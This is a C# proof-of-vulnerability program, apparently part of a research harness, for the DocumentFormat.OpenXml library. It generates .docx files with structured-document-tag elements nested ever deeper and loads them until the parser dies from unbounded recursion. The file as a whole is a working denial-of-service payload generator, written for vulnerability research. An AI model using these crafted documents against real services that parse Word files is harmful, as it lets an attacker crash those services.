// PoV — DocumentFormat.OpenXml, deeply nested WordprocessingML elements. Uses the shared NuGet harness
// (ttt/nuget/Ttt.PovRunner): generate g(n), consume, one line per level until the consumer dies or the
// watchdog fires.
//
//   dotnet run                      escalate g(1), g(2), ...
//   dotnet run -- --emit ../input   rewrite the committed payloads
//
// Built from the .NET TTT finding for this loader (results/ttt-analysis.txt): the self-referential
// OpenXmlCompositeElement -> OpenXmlElement composite and its triggered DOM-build traversal reachable
// from WordprocessingDocument.Open. The payload is a minimal .docx whose document.xml body carries
// structured-document-tags (<w:sdt><w:sdtContent>...) nested n deep; loading the main part builds the
// element tree, recursing once per level.
using System.IO.Compression;
using System.Text;
using Ttt.PovRunner;
using DocumentFormat.OpenXml.Packaging;

const string W = "http://schemas.openxmlformats.org/wordprocessingml/2006/main";

// Build a minimal .docx (ZIP) whose body nests <w:sdt><w:sdtContent> n deep around one paragraph.
static byte[] Generate(int level)
{
    var n = Math.Max(1, level);

    var body = new StringBuilder();
    body.Append("<?xml version=\"1.0\" encoding=\"UTF-8\" standalone=\"yes\"?>");
    body.Append("<w:document xmlns:w=\"").Append(W).Append("\"><w:body>");
    for (var i = 0; i < n; i++) body.Append("<w:sdt><w:sdtContent>");
    body.Append("<w:p/>");
    for (var i = 0; i < n; i++) body.Append("</w:sdtContent></w:sdt>");
    body.Append("</w:body></w:document>");

    const string contentTypes =
        "<?xml version=\"1.0\" encoding=\"UTF-8\" standalone=\"yes\"?>" +
        "<Types xmlns=\"http://schemas.openxmlformats.org/package/2006/content-types\">" +
        "<Default Extension=\"rels\" ContentType=\"application/vnd.openxmlformats-package.relationships+xml\"/>" +
        "<Override PartName=\"/word/document.xml\" ContentType=\"application/vnd.openxmlformats-officedocument.wordprocessingml.document.main+xml\"/>" +
        "</Types>";
    const string rels =
        "<?xml version=\"1.0\" encoding=\"UTF-8\" standalone=\"yes\"?>" +
        "<Relationships xmlns=\"http://schemas.openxmlformats.org/package/2006/relationships\">" +
        "<Relationship Id=\"rId1\" Type=\"http://schemas.openxmlformats.org/officeDocument/2006/relationships/officeDocument\" Target=\"word/document.xml\"/>" +
        "</Relationships>";

    using var ms = new MemoryStream();
    using (var zip = new ZipArchive(ms, ZipArchiveMode.Create, leaveOpen: true))
    {
        Write(zip, "[Content_Types].xml", contentTypes);
        Write(zip, "_rels/.rels", rels);
        Write(zip, "word/document.xml", body.ToString());
    }
    return ms.ToArray();

    static void Write(ZipArchive zip, string name, string content)
    {
        var e = zip.CreateEntry(name, CompressionLevel.Fastest);
        using var w = new StreamWriter(e.Open(), new UTF8Encoding(false));
        w.Write(content);
    }
}

static void Consume(byte[] data)
{
    using var ms = new MemoryStream(data);
    using var doc = WordprocessingDocument.Open(ms, false);
    // Accessing the root element loads the whole part DOM, recursing once per nested sdt.
    var root = doc.MainDocumentPart!.Document;
    _ = root.Descendants().Count();
}

return BoundedRunner.Run(args, Generate, Consume, "nested-elements-{0}.docx");
